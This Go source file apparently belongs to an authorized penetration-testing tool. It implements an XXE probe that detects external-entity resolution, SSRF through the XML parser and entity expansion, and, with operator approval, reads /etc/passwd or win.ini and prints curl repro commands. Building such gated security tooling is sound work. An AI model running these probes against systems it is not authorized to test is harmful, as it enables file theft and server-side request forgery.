// Package xxeprobe tests an authorized target's XML surface for XML External
// Entity processing and the rest of the XML parser-configuration family: in-band
// external-entity file read, XInclude file read, server-side fetches performed by
// the parser on an attacker-chosen URI, and exposure to entity expansion.
//
// WHY THIS EXISTS. The arsenal could inject into query parameters (webinject,
// ssti, sqliexploit) and read JSON APIs, but it had no way to put an XML DOCUMENT
// in front of a target. That left a whole surface dark: SOAP services, XML
// import/export endpoints, SVG and OOXML upload paths, RSS/sitemap ingesters, and
// every "application/xml" API that a framework wired to a default-configured
// parser. XXE is still the highest-yield finding on that surface — it reads local
// files and it makes the server fetch URLs for you — and nothing here could even
// send a DOCTYPE.
//
// WHAT COUNTS AS A FINDING, AND WHAT DOES NOT. Four decisions, each made from the
// response and each with a control:
//
//   - FILE READ (critical). An entity, or an XInclude, pointed at a conventional
//     sensitive path returns content whose SHAPE is a Unix account database or a
//     Windows profile INI, and the same endpoint's benign control response does
//     not contain it. The decision is `detect.go:readFileEvidence` — a property of
//     the two formats, not a string from any lab.
//   - EXTERNAL FETCH (high). An entity pointed at a URL ON THE TARGET ITSELF comes
//     back as content: the parser performed a server-side request to a URI the
//     caller chose, which is SSRF through the XML parser.
//   - EXTERNAL-URI RESOLUTION ATTEMPT (medium). An entity pointed at a
//     non-existent local path makes the endpoint surface the URI we chose, which
//     proves the parser tried to resolve it. Nothing is read and nothing is
//     fetched; this is the cheap, no-exfiltration proof that the parser is
//     mis-configured, and it is why the detect mode is worth running on its own.
//   - ENTITY EXPANSION EXPOSURE (medium). A BOUNDED nested-entity document comes
//     back expanded, proving DTD entity expansion is not prohibited. See the long
//     comment on the expansion constants in detect.go: this is a denial-of-service
//     class and the probe deliberately cannot be scaled up.
//
// Not a finding: "this endpoint accepts XML", "this endpoint rejected my
// document", "there was no XML endpoint here". Those are statements about the
// invocation or about correct behaviour; they go in res.Output (see
// action.Result.NothingToTest) and, for a real XML sink, into res.Assets so a
// later stage can aim at it.
//
// EVERY PROBE HAS A CONTROL, because this surface is full of endpoints that look
// vulnerable and are not. An XML validator that echoes the document back shows
// the caller its own payload, including the URI it chose and the literal text of
// a nested entity declaration; a naive detector reads its own request and reports
// XXE. So: the benign document's response is kept per endpoint and every decision
// is "present now, absent then"; the echo control (a token in element text, no
// DTD at all) disqualifies the resolution-attempt test entirely at an endpoint
// that reflects input; and the expansion test counts the longest RUN of the
// repeated unit, which an echo cannot inflate past the fan-out it was sent with.
//
// CATEGORY AND RISK: exploit / high, and the reason is the file read. The tool
// can make a target hand over /etc/passwd, so its authoritative ceiling says so —
// splitting the file read into a second adapter to win a lower category for the
// detection half would be gaming the guard, which gates on Category() and
// MaxRisk() precisely because a tool's own account of itself is not trusted. The
// cost is real and is stated here: an engagement that allows only recon and scan
// cannot run even the detection mode. That is the conservative error.
//
// APPROVAL: implements tool.ApprovalGater. The default mode ("detect") sends no
// probe that can exfiltrate file content and needs no approval. Reading files
// (mode=read / mode=exploit, or an explicit file= path) is forced through
// operator approval regardless of the run's global RequireApproval setting,
// because retrieving a file off a client's host is exactly the step a human
// should sign. An unattended run therefore stays HELD at the file read, which is
// the correct outcome and is recorded in the answer key rather than worked around.
//
// NOTHING IS EVER POINTED OFF-TARGET. The fetch probe's URI is the target's own
// base URL. There is no public collaborator domain in this adapter and no
// third-party host: blind XXE over a real OOB channel belongs to oobcheck, which
// already owns internal/oob, and this adapter stays in-band on purpose. The
// honest gap: an endpoint that resolves entities but returns nothing of the
// result is invisible here (see LANE-xxe.md).
//
// The HTTP client is built with a NIL Transport like every other HTTP adapter, so
// internal/evidence archives every exchange behind every finding for free.
package xxeprobe

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"sort"
	"strings"
	"time"

	"github.com/dukotah/tyto/internal/action"
	"github.com/dukotah/tyto/internal/state"
)

// Tool implements the XML-surface probe.
type Tool struct{ http *http.Client }

// New returns an xxeprobe Tool.
func New() *Tool {
	return &Tool{http: &http.Client{
		Timeout: 10 * time.Second,
		// Do not follow redirects. A 302 to a login page is the endpoint
		// REFUSING the document; following it would analyse the login page and
		// attribute whatever it says to the XML endpoint.
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}}
}

func (t *Tool) Name() string              { return "xxeprobe" }
func (t *Tool) Category() action.Category { return action.CategoryExploit }
func (t *Tool) MaxRisk() action.RiskLevel { return action.RiskHigh }

// NeedsApproval forces operator sign-off for the probes that can retrieve file
// content from the target. The detection mode — resolution attempt, server-side
// fetch of an in-scope URL, bounded expansion — exfiltrates nothing and runs
// under the normal risk path.
//
// Fails SAFE in the sense the interface documents: anything that is not the
// recognised detect mode is treated as the exfiltrating mode, so a typo in the
// mode parameter asks for approval rather than silently reading files.
func (t *Tool) NeedsApproval(params map[string]string) bool {
	return readsFiles(params)
}

// readsFiles reports whether this invocation is allowed to attempt file
// retrieval. Default (no params, or mode=detect) is NO.
func readsFiles(params map[string]string) bool {
	if strings.TrimSpace(params["file"]) != "" {
		return true
	}
	switch strings.ToLower(strings.TrimSpace(params["mode"])) {
	case "", "detect", "scan", "probe":
		return false
	default:
		return true
	}
}

const (
	maxBody      = 128 << 10 // response read cap per request
	maxCandidate = 24        // conventional paths probed for an XML sink
	maxSinks     = 8         // XML sinks deep-probed per run
)

// defaultPaths is where an XML or SOAP document is conventionally posted. The
// list decides only WHERE TO LOOK when the operator (or a crawl stage) did not
// say; every decision about whether a parser is mis-configured is made from the
// response. It is framework-neutral and reasoned in groups:
//
//	generic XML APIs            /xml /api/xml /xmlrpc /rpc /parse /validate
//	SOAP dispatchers            /soap /soap/v1 /api/soap /services /service /ws
//	document ingest / exchange  /import /export /upload /feed /rss /sitemap
//	Java/.NET conventions       /axis2/services /xmlrpc.php /soap.asmx /service.svc
//
// Nothing here is named after any lab: a lab that plants an XML endpoint at a
// conventional path is planting it where real ones live, which is the point.
var defaultPaths = []string{
	"/xml", "/api/xml", "/xmlrpc", "/xmlrpc.php", "/rpc", "/parse", "/validate",
	"/soap", "/soap/v1", "/api/soap", "/services", "/service", "/ws",
	"/soap.asmx", "/service.svc", "/axis2/services",
	"/import", "/export", "/upload", "/feed", "/rss", "/sitemap",
	"/api", "/",
}

// readPaths are the conventional read targets for the file-read probe: the two
// files every XXE write-up on either platform reaches for, because they are
// world-readable, present by default, and have a recognisable format. They are
// OS facts, not lab facts. An operator can override with file=.
var readPaths = []string{"file:///etc/passwd", "file:///c:/windows/win.ini"}

// benignProbe is a path that cannot legitimately exist. An endpoint that answers
// it like a real one answers everything, so nothing could be attributed to a
// path and no control would mean anything.
const benignProbe = "/tyto-xxeprobe-nonexistent-r4k8d"

// resolveToken rides inside the URI of the resolution-attempt probe. Seeing it
// come back is what proves the parser read the URI we chose; it is fixed rather
// than random so a finding is reproducible by hand from Repro.
const resolveToken = "tyto-xxe-resolve-7qf3"

func (t *Tool) Execute(ctx context.Context, a action.Action) (action.Result, error) {
	res := action.Result{ActionID: a.ID, Tool: t.Name(), StartedAt: time.Now().UTC()}

	target := normalizeURL(a.Target)
	u, err := url.Parse(target)
	if err != nil || u.Host == "" {
		res.Err = "unparseable target: " + a.Target
		res.Output = res.Err
		res.FinishedAt = time.Now().UTC()
		return res, nil
	}
	origin := u.Scheme + "://" + u.Host

	// The catch-all guard, before any probe: an endpoint that accepts a document
	// at a path that does not exist accepts everything, and every control below
	// would compare two copies of the same catch-all page.
	//
	// Its response is also kept, as the CHROME BASELINE: it is this app
	// answering a request that reached no real handler, which is the cheapest
	// available sample of the markup the app wraps round everything — nav bar,
	// footer, template. Anything present in it proves nothing about an XML
	// parser, and the fetch class now refuses to decide on it.
	code, chromeBase, err := t.post(ctx, origin+benignProbe, plainXML, plainXML.doc("", "<data>ok</data>"), a.Cookie)
	if err != nil {
		res.Err = err.Error()
		res.Output = fmt.Sprintf("%s: no HTTP response (%v)", origin, err)
		res.FinishedAt = time.Now().UTC()
		return res, nil
	}
	if code < 400 {
		return res.NothingToTest("%s: HTTP %d when a document is posted to a non-existent path, "+
			"so no response can be attributed to a real XML endpoint; skipped", origin, code), nil
	}

	// What the external-fetch probe will aim at: the target's own base URL, which
	// is in scope by construction. Fetched once, by us, so the proof is "the
	// parser returned content only this URL serves".
	//
	// The needle must be a line of `/` that the app does NOT print on a page it
	// renders for a request that went nowhere — otherwise "the parser fetched
	// this URL" and "the app rendered any page at all" are the same observation.
	fetchURI := origin + "/"
	fetchChunk := ""
	if _, body, ferr := t.get(ctx, fetchURI, a.Cookie); ferr == nil {
		fetchChunk = distinctiveChunk(body, chromeBase)
	}

	candidates := operatorPaths(a.Params)
	explicit := len(candidates) > 0
	if !explicit {
		candidates = defaultPaths
		if u.Path != "" && u.Path != "/" {
			// The operator pointed at a specific URL. Test it first and keep the
			// conventional list behind it.
			candidates = append([]string{u.Path}, candidates...)
		}
	}
	if len(candidates) > maxCandidate {
		candidates = candidates[:maxCandidate]
	}

	var (
		sinks    []string // XML-accepting endpoints, in probe order
		probed   int
		seen     = map[string]bool{}
		hits     int
		findings []state.Finding
	)
	for _, p := range candidates {
		if ctx.Err() != nil || probed >= maxSinks {
			break
		}
		endpoint := origin + ensureSlash(p)
		if seen[endpoint] {
			continue
		}
		seen[endpoint] = true

		sh, base, refusal, ok := t.acceptsXML(ctx, endpoint, a.Cookie)
		if !ok {
			continue
		}
		sinks = append(sinks, endpoint+" ("+sh.name+")")
		probed++

		fs := t.probe(ctx, a, endpoint, sh, base, refusal, chromeBase, fetchURI, fetchChunk)
		for i := range fs {
			hits++
			fs[i].ID = fmt.Sprintf("XXE-%s-%d", a.ID, hits)
			findings = append(findings, fs[i])
		}
	}

	res.Findings = findings
	res.Assets = sinkAssets(sinks, a.ID, t.Name())

	switch {
	case len(sinks) == 0:
		return res.NothingToTest("%s: no endpoint accepted an XML document out of %d candidate path(s), "+
			"so there was no XML parser to test; aim this at a known XML/SOAP endpoint with "+
			"path=<p> (e.g. one webcrawl or apidocs discovered)", origin, len(candidates)), nil
	case hits == 0:
		return res.NothingToTest("%s: %d XML sink(s) accepted a document (%s) and none mis-handled "+
			"entities — no external-entity resolution, no server-side fetch, no nested expansion%s; "+
			"nothing to report", origin, len(sinks), strings.Join(sinks, ", "), modeNote(a.Params)), nil
	}
	res.Success = true
	res.Output = fmt.Sprintf("%s: %d XML sink(s) probed (%s), %d XML-parser issue(s)%s",
		origin, len(sinks), strings.Join(sinks, ", "), hits, modeNote(a.Params))
	res.FinishedAt = time.Now().UTC()
	return res, nil
}

// modeNote says, in the output of every run, whether the file-read probes ran.
// Without it "no issues" reads the same whether the dangerous half was skipped
// or tried, and an operator cannot tell a clean endpoint from an unapproved one.
func modeNote(params map[string]string) string {
	if readsFiles(params) {
		return " [mode=read: file retrieval attempted]"
	}
	return " [mode=detect: no file-retrieval probe sent; re-run with mode=read (operator approval " +
		"required) to attempt a file read]"
}

// probe runs every enabled probe against one confirmed XML sink and returns the
// findings it could prove.
//
// THE THREE CONTROLS, and why one was not enough:
//
//	base       this endpoint's response to a benign, entity-free document. It is
//	           the SUCCESS path, a 2xx, so it shows nothing of what the app
//	           prints when the parser objects to something.
//	refusal    this endpoint's response to a MALFORMED document. That is the
//	           error path, which is where a parser's refusal of a DTD also goes,
//	           and where a framework's debug page and the site template live.
//	chromeBase the app's response to a document posted at a path that cannot
//	           exist. Site-wide markup, with no handler involved at all.
//
// The fetch class decided on `base` alone and reported SSRF through the parser
// against a hardened app whose only sin was rendering its error page with the
// same nav bar as its homepage. A needle that any of the three baselines
// already contains is not evidence of anything.
func (t *Tool) probe(ctx context.Context, a action.Action, endpoint string, sh shape,
	base, refusal, chromeBase, fetchURI, fetchChunk string) []state.Finding {
	var out []state.Finding

	// ---- the echo control -------------------------------------------------
	// An endpoint that reflects the document back shows the caller its own URI,
	// so the resolution-attempt test cannot distinguish a parser that read the
	// URI from a server that quoted it. Establish that first, with no DTD at all.
	echoes := false
	if _, body, err := t.post(ctx, endpoint, sh, sh.doc("", "<data>"+resolveToken+"</data>"), a.Cookie); err == nil {
		echoes = strings.Contains(body, resolveToken)
	}

	// ---- external-URI resolution attempt (no exfiltration) ----------------
	if !echoes {
		uri := "file:///" + resolveToken + "/nonexistent"
		doc := sh.doc(externalEntityDTD(uri), resolveProbeBody())
		_, body, err := t.post(ctx, endpoint, sh, doc, a.Cookie)
		// THE SECOND ECHO CONTROL, and why the first one is not enough. The
		// DTD-less control above only exercises the endpoint's SUCCESS path. A
		// correctly configured parser refuses the DTD, and that refusal goes
		// down the error path — where a framework in debug mode prints the
		// request body. The URI then comes back without anything having
		// resolved it. echoToken rides in the same document as ordinary element
		// text, which no entity resolution can surface, so finding it means the
		// response carries the request and the class is not earned.
		requestEchoed := strings.Contains(body, echoToken)
		if err == nil && !requestEchoed &&
			strings.Contains(body, resolveToken) && !strings.Contains(base, resolveToken) {
			out = append(out, state.Finding{
				Title:    "XML parser resolves external entities (" + sh.name + " transport)",
				Severity: state.SeverityMedium,
				Target:   endpoint,
				Tool:     "xxeprobe",
				Description: "The endpoint declared no objection to an internal DTD subset and surfaced " +
					"the URI of an external general entity it was asked to resolve. Two echo controls " +
					"rule out the response merely quoting the request back: a control document carrying " +
					"the same marker as element text, with no DTD at all, was NOT reflected; and the " +
					"probe document itself carried a second marker (" + echoToken + ") as ordinary " +
					"element text, which no entity resolution can surface, and that marker did NOT come " +
					"back while the URI did. So the URI was surfaced by the parser's handling of the " +
					"declaration and not by an echo of the document. External entity processing is " +
					"enabled on this parser. Nothing was read and nothing was fetched: the URI pointed " +
					"at a non-existent local path, so this is the mis-configuration itself rather than " +
					"its consequence.",
				Evidence: "posted " + sh.ctype + " document declaring <!ENTITY " + entityName +
					" SYSTEM \"" + uri + "\">; response surfaced the chosen URI and did NOT contain the " +
					"document's own control marker " + echoToken + ":\n" +
					excerpt(body, resolveToken, 400),
				Repro: "curl -s -X POST -H 'Content-Type: " + sh.ctype + "' --data-binary " +
					shellQuote(doc) + " " + endpoint,
				Impact: "A parser that resolves external entities can be made to read local files and to " +
					"issue requests from the server to hosts the caller chooses. Both follow from this " +
					"setting; proving either one requires sending a payload that retrieves content, which " +
					"this adapter does only under explicit operator approval.",
				CVSS:      "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
				Validated: true,
			})
		}
	}

	// ---- server-side fetch on a URI the caller chose (SSRF via the parser) --
	// Two forms, because disabling DOCTYPE processing without disabling XInclude
	// is a common half-fix and the second form goes straight past it.
	if fetchChunk != "" {
		forms := []struct {
			label string
			doc   string
		}{
			{"external general entity", sh.doc(externalEntityDTD(fetchURI), entityRefBody())},
			{"XInclude", sh.doc("", xincludeBody(fetchURI))},
		}
		for _, f := range forms {
			code, body, err := t.post(ctx, endpoint, sh, f.doc, a.Cookie)
			if err != nil || !strings.Contains(body, fetchChunk) {
				continue
			}
			// THE STATUS GATE. A parser that fetched a URI and handed back its
			// content did so in a parse RESULT. Content that appears only
			// inside a 4xx/5xx body is overwhelmingly the app's own error page
			// — which is where a refusal of the DTD lands, wearing the site
			// template. The cost is stated honestly: a parser that fetches and
			// then returns the content only in an error response is missed
			// here. Missing it is silence; claiming it is a high-severity lie.
			if code < 200 || code >= 300 {
				continue
			}
			// The needle must distinguish the fetch from every page this app
			// renders on its own: the success control, the parse-error control,
			// and the no-handler control.
			if containsAny([]string{base, refusal, chromeBase}, fetchChunk) {
				continue
			}
			out = append(out, state.Finding{
				Title:    "XML parser performs server-side fetches of caller-supplied URIs (" + f.label + ")",
				Severity: state.SeverityHigh,
				Target:   endpoint,
				Tool:     "xxeprobe",
				Description: "A " + f.label + " pointing at " + fetchURI + " was resolved by the server " +
					"and its CONTENT came back in the response: the parser issued an HTTP request to a " +
					"URI supplied in the document. This is server-side request forgery through the XML " +
					"parser. The URI used is the target's own base URL — in scope, and nothing was sent " +
					"anywhere else — but the server placed no restriction on it, so any URI the server " +
					"can reach is reachable this way.",
				Evidence: fmt.Sprintf("resolved content matched what %s serves (needle %s), returned in "+
					"a HTTP %d parse result; the needle is absent from all three control responses "+
					"from this app — the benign document's reply, the malformed document's reply, and "+
					"a document posted at a path that does not exist — so it is not site template "+
					"markup:\n%s", fetchURI, shortQuote(fetchChunk), code, excerpt(body, fetchChunk, 600)),
				Repro: "curl -s -X POST -H 'Content-Type: " + sh.ctype + "' --data-binary " +
					shellQuote(f.doc) + " " + endpoint,
				Impact: "Requests issued by the server reach internal-only services, cloud instance " +
					"metadata and anything else routable from the host, and the response is returned to " +
					"the caller — the usual route to cloud credentials and to hosts with no external " +
					"exposure at all.",
				CVSS:      "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N",
				Validated: true,
			})
			break // one proof of the class per endpoint
		}
	}

	// ---- bounded entity-expansion exposure --------------------------------
	// NOT a denial-of-service attempt: 1 KiB of replacement text, fixed, with no
	// knob. See the expansion constants in detect.go.
	expDoc := sh.doc(expansionDTD(), expansionBody())
	if _, body, err := t.post(ctx, endpoint, sh, expDoc, a.Cookie); err == nil {
		runs := expansionRuns(body)
		if runs >= expansionMinRuns && expansionRuns(base) < expansionMinRuns {
			out = append(out, state.Finding{
				Title:    "XML parser expands nested entities (entity-expansion exposure)",
				Severity: state.SeverityMedium,
				Target:   endpoint,
				Tool:     "xxeprobe",
				Description: fmt.Sprintf("A document declaring %d levels of nested internal entities, "+
					"each referencing the level below it %d times, came back EXPANDED: the parser "+
					"performed %d substitutions of the innermost text. DTD entity expansion is not "+
					"prohibited on this endpoint, which is the configuration a billion-laughs "+
					"denial-of-service relies on. tyto measured the exposure and did not exploit it: "+
					"the probe is fixed at %d bytes of replacement text, it has no scaling parameter, "+
					"and no attempt was made to exhaust the target.",
					expansionDepth, expansionFanout, runs,
					len(expansionUnit)*pow(expansionFanout, expansionDepth)),
				Evidence: fmt.Sprintf("longest run of the repeated unit in the response: %d copies "+
					"(the request itself contains at most %d consecutively, so an echo cannot reach "+
					"this); control response: %d\n%s", runs, expansionFanout,
					expansionRuns(base), excerpt(body, strings.Repeat(expansionUnit, expansionFanout), 400)),
				Repro: "curl -s -X POST -H 'Content-Type: " + sh.ctype + "' --data-binary " +
					shellQuote(expDoc) + " " + endpoint,
				Impact: "An unbounded version of this document is a few hundred bytes that expands to " +
					"gigabytes, exhausting memory or CPU in the parser and taking the service down. The " +
					"fix is the parser setting, not a size limit on the request.",
				CVSS:      "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H",
				Validated: true,
			})
		}
	}

	// ---- file retrieval (operator-approved only) --------------------------
	if !readsFiles(a.Params) {
		return out
	}
	targets := readPaths
	if f := strings.TrimSpace(a.Params["file"]); f != "" {
		targets = []string{normalizeFileURI(f)}
	}
	for _, uri := range targets {
		forms := []struct {
			label string
			doc   string
		}{
			{"external general entity", sh.doc(externalEntityDTD(uri), entityRefBody())},
			{"XInclude", sh.doc("", xincludeBody(uri))},
		}
		done := false
		for _, f := range forms {
			_, body, err := t.post(ctx, endpoint, sh, f.doc, a.Cookie)
			if err != nil {
				continue
			}
			ev, ok := readFileEvidence(body, base)
			if !ok {
				continue
			}
			out = append(out, state.Finding{
				Title:    "XML External Entity file disclosure (" + f.label + ")",
				Severity: state.SeverityCritical,
				Target:   endpoint,
				Tool:     "xxeprobe",
				Description: "A " + f.label + " pointing at " + uri + " caused the endpoint to return " +
					"the contents of a local file. The response carries lines with the structure of a " +
					ev.kind + " that the same endpoint's benign control response does not contain, so " +
					"the content came from the host's filesystem and not from the request. This is " +
					"arbitrary local file read as the service account.",
				Evidence: "retrieved " + uri + " via " + f.label + "; " + ev.kind +
					" records returned (quoted verbatim, truncated):\n" + strings.Join(ev.lines, "\n"),
				Repro: "curl -s -X POST -H 'Content-Type: " + sh.ctype + "' --data-binary " +
					shellQuote(f.doc) + " " + endpoint,
				Impact: "Any file readable by the service account can be retrieved: configuration with " +
					"database credentials, private keys, cloud credential files, application source. In " +
					"a container it also exposes the service-account token, which usually leads directly " +
					"to the orchestrator API.",
				CVSS:      "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
				Validated: true,
			})
			done = true
			break
		}
		if done {
			break // one proven read is the class; do not keep pulling files
		}
	}
	return out
}

// acceptsXML decides whether endpoint is an XML sink and which transport it
// speaks, and returns that transport's benign control response AND its response
// to the malformed document.
//
// The decision is behavioural, not nominal: a well-formed document must be
// ACCEPTED (2xx) and a malformed one must be answered DIFFERENTLY. The second
// half is what rules out an endpoint that returns 200 to any body — against
// which every control in probe() would be a comparison of two identical pages.
// TestEndpointIndifferentToWellFormednessIsNotAParser covers exactly that, and
// exists because an audit disabled this comparison and the whole suite stayed
// green.
//
// The malformed document's reply is returned because it is the only cheap sample
// of the endpoint's ERROR path, which is where a hardened parser's refusal of a
// DTD goes and therefore where a shared site template or a debug page shows up.
// probe() uses it as a control; see the baseline note there.
func (t *Tool) acceptsXML(ctx context.Context, endpoint, cookie string) (shape, string, string, bool) {
	for _, sh := range shapes {
		code, body, err := t.post(ctx, endpoint, sh, sh.doc("", "<data>ok</data>"), cookie)
		if err != nil || code < 200 || code >= 300 {
			continue
		}
		mcode, mbody, merr := t.post(ctx, endpoint, sh, sh.malformed(), cookie)
		if merr != nil {
			continue
		}
		if mcode == code && mbody == body {
			// Indifferent to well-formedness: not a parser.
			continue
		}
		return sh, body, mbody, true
	}
	return shape{}, "", "", false
}

func (t *Tool) post(ctx context.Context, u string, sh shape, body, cookie string) (int, string, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, u, strings.NewReader(body))
	if err != nil {
		return 0, "", err
	}
	req.Header.Set("Content-Type", sh.ctype)
	req.Header.Set("User-Agent", "tyto-xxeprobe")
	req.Header.Set("Accept", "application/xml, text/xml, application/json, text/plain, */*;q=0.8")
	if sh.action {
		// Many SOAP 1.1 dispatchers route on this header and 500 without it. The
		// value is intentionally empty-quoted: we are not naming an operation.
		req.Header.Set("SOAPAction", `""`)
	}
	if cookie != "" {
		req.Header.Set("Cookie", cookie)
	}
	return t.do(req)
}

func (t *Tool) get(ctx context.Context, u, cookie string) (int, string, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, u, nil)
	if err != nil {
		return 0, "", err
	}
	req.Header.Set("User-Agent", "tyto-xxeprobe")
	if cookie != "" {
		req.Header.Set("Cookie", cookie)
	}
	return t.do(req)
}

func (t *Tool) do(req *http.Request) (int, string, error) {
	resp, err := t.http.Do(req)
	if err != nil {
		return 0, "", err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, maxBody))
	return resp.StatusCode, string(b), nil
}

// operatorPaths reads an operator- or chain-supplied path list. Most real XML
// endpoints are not conventionally named, and a stage that already discovered one
// should not have to re-probe two dozen guesses.
func operatorPaths(params map[string]string) []string {
	raw := params["path"]
	if raw == "" {
		raw = params["paths"]
	}
	var out []string
	for _, p := range strings.Split(raw, ",") {
		if p = strings.TrimSpace(p); p != "" {
			out = append(out, p)
		}
	}
	return out
}

// sinkAssets promotes each confirmed XML sink to an endpoint asset, so the asset
// graph and the coverage ledger see a surface that was found behaviourally and a
// later stage (or a re-run in read mode) can aim straight at it.
func sinkAssets(sinks []string, actionID, tool string) []state.Asset {
	sort.Strings(sinks)
	now := time.Now().UTC()
	out := make([]state.Asset, 0, len(sinks))
	for _, s := range sinks {
		u, transport := s, ""
		if i := strings.Index(s, " ("); i > 0 {
			u, transport = s[:i], strings.Trim(s[i+1:], "()")
		}
		out = append(out, state.Asset{
			ID:    u,
			Type:  "endpoint",
			Value: u,
			Attrs: map[string]string{
				"kind":      "xml-sink",
				"transport": transport,
				"discovery": "accepted a well-formed XML document and rejected a malformed one",
			},
			FoundBy:   tool + ":" + actionID,
			FirstSeen: now,
		})
	}
	return out
}

func ensureSlash(p string) string {
	if strings.HasPrefix(p, "/") {
		return p
	}
	return "/" + p
}

// normalizeFileURI lets an operator pass either a bare path or a full URI.
func normalizeFileURI(p string) string {
	if strings.Contains(p, "://") {
		return p
	}
	return "file:///" + strings.TrimPrefix(p, "/")
}

// shellQuote renders a document as a single-quoted shell argument so Repro is
// something an operator can paste. XML documents contain double quotes, never
// single ones in anything this package builds, but the escape is done properly
// regardless.
func shellQuote(s string) string {
	return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'"
}

func shortQuote(s string) string {
	if len(s) > 48 {
		s = s[:48] + "..."
	}
	return `"` + s + `"`
}

func pow(b, e int) int {
	r := 1
	for i := 0; i < e; i++ {
		r *= b
	}
	return r
}

func normalizeURL(target string) string {
	if strings.Contains(target, "://") {
		return target
	}
	if strings.HasSuffix(target, ":443") || strings.HasSuffix(target, ":8443") {
		return "https://" + target
	}
	return "http://" + target
}
